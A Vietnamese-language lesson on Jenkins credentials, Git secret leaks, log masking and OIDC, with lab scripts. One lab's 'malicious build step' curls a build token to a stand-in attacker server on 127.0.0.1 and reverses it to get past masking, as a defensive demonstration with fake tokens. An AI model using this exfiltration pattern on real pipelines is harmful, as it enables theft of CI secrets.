<div class="kv"><span class="k">Secret</span><span class="v">A value that lets whoever holds it act: password, token, private key.</span></div>
<div class="kv"><span class="k">Credential</span><span class="v">A Jenkins record with an ID, a kind, a scope and the secret part.</span></div>
<div class="kv"><span class="k">Credential ID</span><span class="v">The name a Jenkinsfile calls; once set it does not change.</span></div>
<div class="kv"><span class="k">Store / domain</span><span class="v">The container of credentials and a compartment inside it.</span></div>
<div class="kv"><span class="k">Masking</span><span class="v">Replacing a value with **** in logs; it does not stop the value being carried away.</span></div>
<div class="kv"><span class="k">Rotation</span><span class="v">Issuing a new key and revoking the old one at the source.</span></div>
<div class="kv"><span class="k">OIDC (OpenID Connect)</span><span class="v">Proving identity with a signed token to receive short-lived access.</span></div>
<div class="kv"><span class="k">Federated identity</span><span class="v">The cloud trusts a token issued by Jenkins/GitLab and exchanges it for temporary access, so no access key is stored.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Editing a file does not remove a secret from Git history: change the key first.</li>
<li>Log masking only handles log text; code running in the build still holds the real value.</li>
<li>The Jenkinsfile records only IDs; values are stored encrypted on the controller.</li>
<li>Choose meaningful IDs from the start, because they cannot be changed.</li>
<li>Before adding a long-lived key, ask whether it needs to outlive one build.</li>
<li>On an unfamiliar project, inventory secrets by name, environment and keeper, never by value.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">Kinds, scopes, the System store, the default domain and the ID rules.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">The Handling credentials section, including the interpolation warning.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/credentials-binding/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Credentials Binding plugin</span><span class="lc-sub">withCredentials, masking, and the plugin security advisories.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Masking requirements and why masking is not guaranteed protection.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Installing it and scanning folders and Git history.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GitHub Advisory — tj-actions/changed-files</span><span class="lc-sub">The official record of CVE-2025-30066.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 4 · Bài 4.1 · Nhắc lại về bí mật</span>
<h2>Bí mật phải nằm ngoài Git, và dấu **** trong log không giữ được nó: Jenkins cất bí mật trong một kho, còn Jenkinsfile chỉ gọi tên</h2>
<p class="lead">Bài này trả lời: những gì bạn đã học về bí mật (secret: mật khẩu, token, khoá) dùng lại được ra sao trên Jenkins, và kho credentials (thông tin đăng nhập được cất giữ) là cái gì. Học xong, bạn thêm được một credential giả vào kho, gọi nó bằng ID (mã định danh) từ pipeline, và kiểm kê được một Jenkinsfile lạ đang dùng những bí mật nào.</p>

<p>Tình huống tuần đầu OJT (thực tập tại doanh nghiệp): người hướng dẫn nhắn "stage deploy cần token mới, em thêm vào pipeline nhé". Cách nhanh nhất là dán token vào Jenkinsfile. Đó cũng là cách làm token đó nằm lại trong Git rất lâu sau khi bạn đã "sửa". Bài này chỉ cho bạn chỗ đúng để đặt nó, và vì sao đặt đúng chỗ rồi vẫn chưa đủ.</p>

<h3>Ba điều bạn mang theo từ khoá trước</h3>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Web Security 7.1 — bí mật sống ở đâu</a> và <a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">7.2 — bí mật trong lịch sử Git</a>: bí mật được đưa vào chương trình lúc chạy, không nằm trong mã nguồn; đã commit thì coi như đã lộ. Phần ảnh Docker và log CI có ở <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">7.3</a>.</p></div>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1 — che bí mật</a> (đây là hành vi của <strong>GitHub Actions</strong>): che là phép tìm và thay chuỗi trên dòng log. Giá trị đã bị biến đổi, tệp và request mạng nằm ngoài tầm của nó. Nghi đã lộ thì đổi bí mật trước, dọn log sau. Bộ che của Jenkins là một plugin khác, danh sách dạng chuỗi nó nhận ra cũng khác: xem mục "Che trong log không phải lá chắn" bên dưới.</p></div>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3 — OIDC</a>: job chứng minh nó là ai bằng một token ký sẵn, rồi nhận về quyền sống ngắn, nên không phải lưu khoá cloud lâu dài. Máy chủ SSH thường thì không nhận kiểu đăng nhập này.</p></div>
<p>Bài này không dạy lại ba phần đó. Nó trả lời: trên Jenkins thì ba ý ấy trông thế nào, và cái gì là mới.</p>
<table>
<thead><tr><th>Việc</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Nơi cất</td><td>Secrets của repo, environment, tổ chức (GitHub giữ hộ)</td><td>Kho credentials trên controller (đội bạn tự giữ)</td><td>CI/CD variables của project, group, instance</td></tr>
<tr><td>Gọi trong tệp pipeline</td><td>Tên secret</td><td>ID của credential</td><td>Tên biến</td></tr>
<tr><td>Che log</td><td>***</td><td>**** (plugin Credentials Binding)</td><td>Biến phải được đặt là masked</td></tr>
<tr><td>Bỏ khoá lưu lâu</td><td>OIDC</td><td>Xem <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">bài 4.4</a></td><td>Xem bài 4.4; biến CI/CD của GitLab học ở chương 7</td></tr>
</tbody>
</table>
<p>Liên tưởng cho cả chương: kho credentials là <strong>tủ gửi chìa khoá ở quầy lễ tân</strong>. Mỗi ngăn có một số (ID). Tờ phân công (Jenkinsfile) chỉ ghi "lấy chìa ngăn số 7", không bao giờ dán chiếc chìa lên giấy. Ai photo tờ phân công cũng không mở được cửa nào. Nhưng người được phép <em>sai việc</em> thì vẫn bảo tài xế mang chìa đi đâu cũng được. Hai nửa của câu này là hai nửa của bài.</p>

<h3>Bí mật không vào Git: sửa tệp không phải là xoá</h3>
<p>Đây là Jenkinsfile của người vội. Khối <code>environment</code> đặt biến môi trường cho pipeline (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">bài 2.2</a>). Giá trị bên dưới đã được che bằng tay:</p>
<pre><code class="language-text">environment {
  DEPLOY_TOKEN = 'ghp_****…'
}</code></pre>
<p>Hôm sau họ nhận ra và sửa thành <code>credentials('labflow-deploy-token')</code>. Tệp bây giờ sạch. Lịch sử thì sao? Cần lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (Node 22 trở lên, Git) và <strong>gitleaks</strong> (công cụ dò bí mật trong mã), cài theo trang chính thức của nó. Tạo thư mục <code>jgc-lab/b41</code>, lưu thành <code>01-git-nho.mjs</code>. Token trong đó là giả, được ghép lúc chạy, kho Git là một thư mục tạm cạnh tệp này và bị xoá khi xong:</p>
<pre><code class="language-javascript">// Chạy THẬT git + gitleaks trên một kho tạm: "sửa tệp" không xoá được bí mật khỏi lịch sử.
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { execFileSync, spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const kho = fs.mkdtempSync(fileURLToPath(new URL('tam-git-', import.meta.url)));
// không đọc cấu hình git của máy, dùng tác giả giả
const env = { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 'lab', GIT_AUTHOR_EMAIL: 'lab@example.invalid',
  GIT_COMMITTER_NAME: 'lab', GIT_COMMITTER_EMAIL: 'lab@example.invalid' };
const git = (...a) =&gt; execFileSync('git', a, { cwd: kho, env, encoding: 'utf8' });

// token GIẢ, ghép lúc chạy, có hình dạng giống token GitHub
const chu = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const token = 'gh' + 'p_' + Array.from({ length: 36 }, () =&gt; chu[crypto.randomInt(chu.length)]).join('');

const jenkinsfile = (dong) =&gt; &#96;pipeline {
  agent { label 'linux' }
  environment {
    &#36;{dong}
  }
  stages {
    stage('Deploy') { steps { sh './ci/deploy.sh' } }
  }
}
&#96;;

function quet(lenh) {
  const bc = path.join(kho, '..', path.basename(kho) + '.json');
  const r = spawnSync('gitleaks', [lenh, '--no-banner', '--redact', '--report-format', 'json', '--report-path', bc, '.'],
    { cwd: kho, env, encoding: 'utf8' });
  const ds = JSON.parse(fs.readFileSync(bc, 'utf8'));
  fs.rmSync(bc);
  console.log(&#96;  gitleaks &#36;{lenh}: mã thoát &#36;{r.status}, số phát hiện &#36;{ds.length}&#96;);
  for (const p of ds) console.log(&#96;    luật &#36;{p.RuleID} | &#36;{path.basename(p.File)} dòng &#36;{p.StartLine} | commit "&#36;{p.Message}"&#96;);
}

try {
  git('init', '-q', '-b', 'main');
  fs.writeFileSync(path.join(kho, 'Jenkinsfile'), jenkinsfile(&#96;DEPLOY_TOKEN = '&#36;{token}'&#96;));
  git('add', '.'); git('commit', '-q', '-m', 'them stage deploy');
  fs.writeFileSync(path.join(kho, 'Jenkinsfile'), jenkinsfile(&#96;DEPLOY_TOKEN = credentials('labflow-deploy-token')&#96;));
  git('add', '.'); git('commit', '-q', '-m', 'chuyen token vao kho credentials');

  console.log('== quét CHỈ các tệp đang có');
  quet('dir');
  console.log('== quét cả LỊCH SỬ commit');
  quet('git');
  const con = git('log', '-p', '--all').includes(token);
  console.log(&#96;== "git log -p" còn chứa nguyên token cũ: &#36;{con ? 'CÓ' : 'KHÔNG'}&#96;);
} finally {
  fs.rmSync(kho, { recursive: true, force: true });
}</code></pre>
<p>Chạy <code>node 01-git-nho.mjs</code>. <code>gitleaks dir</code> chỉ nhìn tệp đang có; <code>gitleaks git</code> đọc cả lịch sử. Output chạy thật trên máy soạn:</p>
<div class="out">== quét CHỈ các tệp đang có
  gitleaks dir: mã thoát 0, số phát hiện 0
== quét cả LỊCH SỬ commit
  gitleaks git: mã thoát 1, số phát hiện 1
    luật github-pat | Jenkinsfile dòng 4 | commit "them stage deploy"
== "git log -p" còn chứa nguyên token cũ: CÓ</div>
<p>Tệp sạch, lịch sử bẩn. Ai clone repo cũng đọc được token cũ. Việc phải làm theo thứ tự: <strong>đổi token ở nơi cấp</strong> (tạo mới, thu hồi cũ), cất cái mới vào kho credentials, rồi mới tính chuyện viết lại lịch sử (↪ <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3 — gỡ bí mật khỏi lịch sử</a>).</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "repo riêng tư, lại đã commit xoá rồi, chắc không sao".</strong> Repo riêng tư vẫn được clone về máy của cả đội, về agent build, về bản sao lưu. Commit xoá chỉ thêm một phiên bản mới, không rút phiên bản cũ lại. Cách tránh: coi token đó đã lộ và đổi ngay; đặt công cụ dò chạy trên cả lịch sử.</p></div>
<p>Ngoài Jenkinsfile, bí mật hay vào Git qua: tệp <code>.env</code>, tệp khoá <code>*.pem</code>, tệp cấu hình xuất từ giao diện, và script <code>ci/*.sh</code> có dòng đăng nhập viết cứng.</p>

<h3>Che trong log không phải lá chắn</h3>
<p>Khi pipeline gắn một credential vào biến môi trường, plugin Credentials Binding (phần cắm thêm làm việc "gắn bí mật vào biến") che giá trị đó trong log build thành <code>****</code>. Tài liệu Jenkins nói rõ giới hạn: việc che chỉ giảm nguy cơ <em>vô tình</em> lộ, không ngăn được người cố ý lấy giá trị bằng cách khác. Hãy nhìn tận mắt. Lưu hai tệp. Tệp thứ nhất là một bước build của người có ý xấu:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Một bước build do người sửa được Jenkinsfile viết ra. API_TOKEN và DICH do chương trình gọi đặt.
set -euo pipefail

echo "token: $API_TOKEN"

mkdir -p dist
printf '{"token":"%s"}&#92;n' "$API_TOKEN" &gt; dist/cau-hinh.json
echo "ghi dist/cau-hinh.json xong"

curl -sS --noproxy '*' --max-time 5 --data-binary "$API_TOKEN" "$DICH"
echo "gọi mạng xong"

echo "viết ngược: $(printf '%s' "$API_TOKEN" | rev)"</code></pre>
<p>Tệp thứ hai chạy bước đó thật, bật một máy chủ HTTP giả trên <code>127.0.0.1:20400</code> đóng vai "máy của kẻ xấu", rồi che log bằng một bộ che tối giản:</p>
<pre><code class="language-javascript">// MÔ PHỎNG bộ che log; còn bước shell, tệp ghi ra và request HTTP trên 127.0.0.1 là chạy thật.
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const CONG = 20400;
const buoc = fileURLToPath(new URL('buoc-xau.sh', import.meta.url));
const token = 'gia-' + crypto.randomBytes(8).toString('hex'); // bí mật giả
const che = (chu) =&gt; chu.replaceAll(token, '****'); // bộ che tối giản: thay ĐÚNG chuỗi

let nhan = '';
const may = http.createServer((req, res) =&gt; {
  req.on('data', (d) =&gt; { nhan += d; });
  req.on('end', () =&gt; res.end());
});
const ws = fs.mkdtempSync(fileURLToPath(new URL('tam-ws-', import.meta.url)));
const hen = setTimeout(() =&gt; process.exit(1), 15000);

try {
  await new Promise((ok) =&gt; may.listen(CONG, '127.0.0.1', ok));
  const env = { PATH: process.env.PATH, API_TOKEN: token, DICH: &#96;http://127.0.0.1:&#36;{CONG}/&#96; };
  const log = await new Promise((ok, hong) =&gt; {
    const p = spawn('bash', [buoc], { cwd: ws, env });
    let ra = '';
    p.stdout.on('data', (d) =&gt; { ra += d; });
    p.stderr.on('data', (d) =&gt; { ra += d; });
    p.on('close', (ma) =&gt; (ma === 0 ? ok(ra) : hong(new Error(che(ra)))));
  });
  console.log('MÔ PHỎNG (không phải Jenkins thật) — bộ che chỉ thay đúng chuỗi bí mật trong log');
  console.log('== log người xem thấy');
  process.stdout.write(che(log).replace(/^/gm, '  ').replace(/ {2}$/, ''));
  const tep = fs.readFileSync(path.join(ws, 'dist/cau-hinh.json'), 'utf8');
  console.log('== những chỗ bộ che không đi qua');
  console.log(&#96;  tệp dist/cau-hinh.json chứa nguyên token: &#36;{tep.includes(token) ? 'CÓ' : 'KHÔNG'}&#96;);
  console.log(&#96;  máy nhận ở 127.0.0.1:&#36;{CONG} nhận nguyên token: &#36;{nhan === token ? 'CÓ' : 'KHÔNG'}&#96;);
  const nguoc = log.match(/viết ngược: (&#92;S+)/)[1];
  console.log(&#96;  đảo lại dòng "viết ngược" thì ra token: &#36;{[...nguoc].reverse().join('') === token ? 'CÓ' : 'KHÔNG'}&#96;);
} finally {
  clearTimeout(hen);
  may.close();
  fs.rmSync(ws, { recursive: true, force: true });
}</code></pre>
<p>Chạy <code>node 02-che-khong-chan.mjs</code> (macOS, Linux, hoặc WSL trên Windows):</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — bộ che chỉ thay đúng chuỗi bí mật trong log
== log người xem thấy
  token: ****
  ghi dist/cau-hinh.json xong
  gọi mạng xong
  viết ngược: aadac4cea41cd638-aig
== những chỗ bộ che không đi qua
  tệp dist/cau-hinh.json chứa nguyên token: CÓ
  máy nhận ở 127.0.0.1:20400 nhận nguyên token: CÓ
  đảo lại dòng "viết ngược" thì ra token: CÓ</div>
<p>Dòng đầu trong log rất yên tâm: <code>****</code>. Trong khi đó giá trị đã nằm trong một tệp, đã sang máy khác, và nằm ngay trên log dưới dạng viết ngược. Mô phỏng giữ đúng một quy tắc: <strong>che chỉ tác động lên chữ đi vào log</strong>. Nó <strong>bỏ qua</strong> việc plugin thật còn che thêm vài dạng khác của giá trị, trong đó có Base64 và một số dạng đã được shell đặt nháy; đừng suy từ mô phỏng này ra hành vi của Jenkins. Dòng "viết ngược" in ra khác nhau ở mỗi lần chạy vì token ngẫu nhiên.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Git</span><span class="lz-d">Jenkinsfile chỉ chứa ID. Lộ tệp này chưa lộ giá trị.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Controller</span><span class="lz-d">Tìm credential theo ID, giải mã.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Agent</span><span class="lz-d">Giá trị thật nằm trong biến môi trường hoặc tệp tạm của bước.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Lệnh của bạn</span><span class="lz-d">Làm được mọi thứ với giá trị đó: ghi tệp, gửi mạng, biến đổi.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Log</span><span class="lz-d">Chỉ chặng này có che.</span></div>
</div>
<p>Bộ che cũng là phần mềm và từng có lỗi: trang plugin Credentials Binding liệt kê các cảnh báo bảo mật về che không đúng, trong đó có SECURITY-3499. Vì vậy nhớ cập nhật plugin (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-3-plugin">bài 5.3</a>).</p>
<p><strong>Sự cố có thật để nhớ:</strong> tháng 03/2025, action phổ biến <code>tj-actions/changed-files</code> của GitHub Actions bị chèn mã làm lộ bí mật ra log CI (CVE-2025-30066). Đó không phải Jenkins, nhưng bài học đi theo bạn: mã bên thứ ba chạy trong build thì đứng cùng chỗ với bí mật của build. Trên GitHub bài học là ghim action theo SHA; trên Jenkins hãy hỏi tương tự về plugin, shared library và script tải từ mạng.</p>
<p>Các kiểu lộ riêng của Jenkins (nháy đơn hay nháy kép trong <code>sh</code>, <code>set -x</code>, Script Console) học kỹ ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">bài 4.3</a>. Từ bây giờ chỉ cần giữ một thói quen: lệnh <code>sh</code> có dùng bí mật thì viết trong <strong>nháy đơn</strong>. Tài liệu Jenkins viết rằng không bao giờ dùng nội suy chuỗi Groovy (để Groovy chèn giá trị vào chuỗi trước khi chạy) với credential.</p>

<h3>OIDC: bí mật tốt nhất là bí mật không phải cất</h3>
<p>OIDC (OpenID Connect, chuẩn để một hệ thống chứng minh danh tính với hệ thống khác) đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">bài 6.3 của khoá GitHub Actions</a>. Mang sang đây một câu hỏi để hỏi mỗi khi định thêm credential: <strong>khoá này có cần sống lâu hơn một lần build không?</strong></p>
<table>
<thead><tr><th>Đích</th><th>Nếu cất khoá dài hạn trong Jenkins</th><th>Hướng tốt hơn</th></tr></thead>
<tbody>
<tr><td>Cloud (AWS, Azure…)</td><td>Access key nằm đó tới khi có người đổi</td><td>Danh tính liên kết (cloud tin token do Jenkins/GitLab cấp và đổi nó lấy quyền tạm, không cần lưu access key) hoặc quyền gắn cho máy chạy build (bài 4.4)</td></tr>
<tr><td>VPS qua SSH</td><td>Khoá riêng không hết hạn</td><td>Tài khoản deploy riêng, khoá chỉ chạy được một lệnh (↪ <a href="/courses/deploy-vps/learn?lessonSlug=deploy-13-3-github-actions-deploy">Deploy VPS 13.3</a>)</td></tr>
<tr><td>Registry ảnh Docker, dịch vụ ngoài</td><td>Token dài hạn</td><td>Token quyền hẹp nhất, có hạn, có người chịu trách nhiệm đổi</td></tr>
</tbody>
</table>
<p>Jenkins và GitLab đều có đường làm việc này, nhưng cách cấu hình khác GitHub. Để dành cho bài 4.4; đừng chép trust policy (chính sách tin cậy phía cloud) của GitHub sang, vì bên phát hành token và các claim (trường thông tin trong token) khác nhau.</p>

<h3>Khoá này đi sâu: kho credentials của Jenkins</h3>
<p>Một <strong>credential</strong> trong Jenkins là một bản ghi gồm: ID, mô tả, loại, phạm vi và phần bí mật. Theo tài liệu <em>Using credentials</em>, chúng được cất dạng mã hoá trên controller, và pipeline chỉ dùng chúng qua ID. Chuyện mã hoá bằng khoá nào, khoá nằm đâu, đã xem ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">bài 1.3</a>: ai đọc được cả <code>JENKINS_HOME</code> thì mở được.</p>
<p>Giao diện sắp xếp theo ba lớp lồng nhau. <strong>Store</strong> (kho) là nơi chứa; <strong>domain</strong> (miền) là ngăn trong kho; bên trong là từng credential.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Manage Jenkins → Credentials</div><div class="lz-nsub">Cửa vào danh sách các kho.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Store: System (dưới "Stores scoped to Jenkins")</div><div class="lz-nsub">Kho chung của cả Jenkins. Folder (thư mục chứa job) có thể có kho riêng.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Domain: Global credentials (unrestricted)</div><div class="lz-nsub">Miền mặc định, không đặt giới hạn (unrestricted).</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Credential: ID + loại + phạm vi + bí mật</div><div class="lz-nsub">Thêm bằng nút Add Credentials.</div></div></div>
</div>
<p>Đừng lẫn hai chữ giống nhau: kho tên <em>System</em> (nơi chứa) và phạm vi tên <em>System</em> (ai được dùng: chỉ việc của chính Jenkins, như nối agent). Phạm vi và các loại (Secret text, Username and password, Secret file, SSH Username with private key, Certificate…) học kỹ ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">bài 4.2</a>.</p>
<p>Ba điều về ID mà người mới hay vấp:</p>
<ul>
<li>Ô ID có thể để trống; khi đó Jenkins tự sinh một chuỗi dài ngẫu nhiên, đọc Jenkinsfile không ai biết nó là gì. Hãy tự đặt, ví dụ <code>labflow-prod-registry</code>.</li>
<li>Đã đặt thì <strong>không đổi được</strong>. Muốn đổi tên phải tạo credential mới rồi sửa mọi nơi đang gọi.</li>
<li>Thêm được credential cần quyền <em>Credentials &gt; Create</em>. Nếu Jenkins đang để chế độ "ai đăng nhập cũng làm được mọi thứ" thì ai cũng thêm được (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">bài 5.5</a>).</li>
</ul>

<h3>Chạy thử từng bước: cất một token giả và gọi nó</h3>
<p>Trên Jenkins lab (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>), vào kho System, domain Global, bấm Add Credentials. Chọn Kind (loại) là <em>Secret text</em>, Scope <em>Global</em>, Secret là một chuỗi <strong>bịa ra</strong> như <code>chuoi-gia-de-hoc</code>, ID là <code>labflow-thu-token</code>, rồi lưu. Tạo một job Pipeline thử, dán tệp <code>Jenkinsfile.thu-kho</code> này. Bước <code>withCredentials</code> lấy credential theo ID và gắn vào biến chỉ trong cặp ngoặc của nó:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Thu kho') {
      steps {
        withCredentials([string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN')]) {
          sh 'echo "token: $API_TOKEN"'
          sh 'printf %s "$API_TOKEN" | wc -c'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> ở lệnh <code>echo</code>, chỗ giá trị hiện thành <code>****</code>; ở lệnh <code>wc -c</code>, log in một con số bằng độ dài chuỗi bạn nhập (số byte, không phải giá trị). Đổi ID trong tệp thành một ID không tồn tại thì build đỏ và thông báo lỗi có nêu ID đó. <strong>Đạt khi:</strong> bạn thấy đủ cả ba, và không chỗ nào trong Jenkinsfile chứa chuỗi bí mật.</p></div>
<p>Con số của <code>wc -c</code> cũng là một bài học nhỏ: bạn xác nhận được bí mật đã nạp mà không in nó. Nhưng độ dài cũng là một mẩu thông tin, nên chỉ dùng khi gỡ lỗi rồi bỏ đi.</p>

<h3>Việc của intern: đọc xem một Jenkinsfile đang cần bí mật gì</h3>
<p>Bạn nhận một dự án có sẵn. Trước khi sửa gì, hãy lập <strong>bản kiểm kê</strong> (danh sách mọi credential: tên, loại, môi trường, người giữ; <em>không bao giờ</em> ghi giá trị). Lưu <code>kiem-ke.yaml</code>:</p>
<pre><code class="language-yaml"># Kiểm kê credential: CHỈ ghi tên và thông tin quản lý, KHÔNG BAO GIỜ ghi giá trị
credentials:
  - id: labflow-thu-token
    loai: Secret text
    moi_truong: lab
    nguoi_giu: nhom-lab
  - id: labflow-vps-key
    loai: SSH Username with private key
    moi_truong: production
    nguoi_giu: nhom-van-hanh
  - id: labflow-api-cu
    loai: Secret text
    moi_truong: khong-ro
    nguoi_giu: khong-ro</code></pre>
<p>Và một Jenkinsfile kiểu "nhận bàn giao", lưu thành <code>Jenkinsfile.deploy</code>. <code>credentials('…')</code> trong <code>environment</code> và <code>sshagent</code> là hai cách khác để gọi kho. <code>DB_PASSWORD</code> là chỗ ai đó viết cứng:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    DB_PASSWORD = 'mat-khau-gia'
  }
  stages {
    stage('Day anh') {
      environment {
        REGISTRY = credentials('labflow-registry')
      }
      steps {
        sh './ci/day-anh.sh'
      }
    }
    stage('Deploy') {
      steps {
        sshagent(credentials: ['labflow-vps-key']) {
          sh './ci/deploy.sh'
        }
      }
    }
  }
}</code></pre>
<p>(Hai tệp Jenkinsfile không chạy trong bài; <code>sshagent</code> cần plugin SSH Agent; các script <code>ci/day-anh.sh</code>, <code>ci/deploy.sh</code> là tên minh hoạ.) Chương trình <code>03-doi-chieu-id.mjs</code> đọc hai tệp rồi đối chiếu. Cần <code>npm install js-yaml@4</code> trong <code>b41</code>:</p>
<pre><code class="language-javascript">// Đối chiếu ID credential mà các Jenkinsfile gọi với bản kiểm kê. Đọc tệp bằng regex, không cần Jenkins.
import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const kiemKe = yaml.load(doc('kiem-ke.yaml')).credentials;
const mau = [
  /credentialsId:&#92;s*'([^']+)'/g,                 // withCredentials([...])
  /&#92;bcredentials&#92;(&#92;s*'([^']+)'&#92;s*&#92;)/g,           // environment { X = credentials('id') }
  /sshagent&#92;(&#92;s*credentials:&#92;s*&#92;[&#92;s*'([^']+)'/g, // sshagent (ID đầu tiên)
];
const dangDung = new Set();

console.log('Kiểm tĩnh bằng regex (không phải Jenkins thật)');
for (const tep of ['Jenkinsfile.thu-kho', 'Jenkinsfile.deploy']) {
  const noiDung = doc(tep);
  console.log(&#96;== &#36;{tep}&#96;);
  for (const re of mau) {
    for (const [, id] of noiDung.matchAll(re)) {
      dangDung.add(id);
      const muc = kiemKe.find((c) =&gt; c.id === id);
      console.log(&#96;  &#36;{id}: &#36;{muc ? &#96;có trong kiểm kê (&#36;{muc.moi_truong})&#96; : 'THIẾU trong kiểm kê'}&#96;);
    }
  }
  for (const [, ten] of noiDung.matchAll(/^&#92;s*(&#92;w*(?:TOKEN|PASSWORD|SECRET|KEY)&#92;w*)&#92;s*=&#92;s*'[^']*'/gm)) {
    console.log(&#96;  &#36;{ten}: GIÁ TRỊ GHI CỨNG trong tệp&#96;);
  }
}
console.log('== có trong kiểm kê nhưng không Jenkinsfile nào ở đây gọi');
for (const c of kiemKe.filter((x) =&gt; !dangDung.has(x.id))) console.log(&#96;  &#36;{c.id}&#96;);</code></pre>
<p>Chạy <code>node 03-doi-chieu-id.mjs</code>:</p>
<div class="out">Kiểm tĩnh bằng regex (không phải Jenkins thật)
== Jenkinsfile.thu-kho
  labflow-thu-token: có trong kiểm kê (lab)
== Jenkinsfile.deploy
  labflow-registry: THIẾU trong kiểm kê
  labflow-vps-key: có trong kiểm kê (production)
  DB_PASSWORD: GIÁ TRỊ GHI CỨNG trong tệp
== có trong kiểm kê nhưng không Jenkinsfile nào ở đây gọi
  labflow-api-cu</div>
<p>Ba phát hiện, ba câu hỏi gửi người hướng dẫn: <code>labflow-registry</code> ai giữ, ai đổi? <code>DB_PASSWORD</code> đã nằm trong Git thì đổi lúc nào? <code>labflow-api-cu</code> còn ai dùng không? Câu cuối phải cẩn thận: chương trình chỉ đọc hai tệp. Repo khác, nhánh khác, shared library (mã pipeline dùng chung), job cấu hình bằng giao diện đều có thể đang gọi ID đó. Regex cũng bỏ sót cách viết khác (nháy kép, ID ghép từ biến). Đừng xoá chỉ vì chương trình không thấy.</p>

<h3>Nếu… thì sao?</h3>
<ul>
<li><strong>Nếu</strong> ai đó đẩy được một nhánh vào repo mà multibranch pipeline (job tự tạo build cho từng nhánh) đang xây? Họ sửa Jenkinsfile và gọi bất kỳ ID nào job đó nhìn thấy, rồi làm như <code>buoc-xau.sh</code>. Phòng: credential production không đặt ở chỗ job nhánh nhìn thấy (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">bài 3.3</a>, 4.2).</li>
<li><strong>Nếu</strong> token hết hạn lúc nửa đêm? Bạn đổi giá trị của credential đó trong kho, giữ nguyên ID, không phải sửa Jenkinsfile nào. Đây là lợi ích thật của việc gọi theo tên.</li>
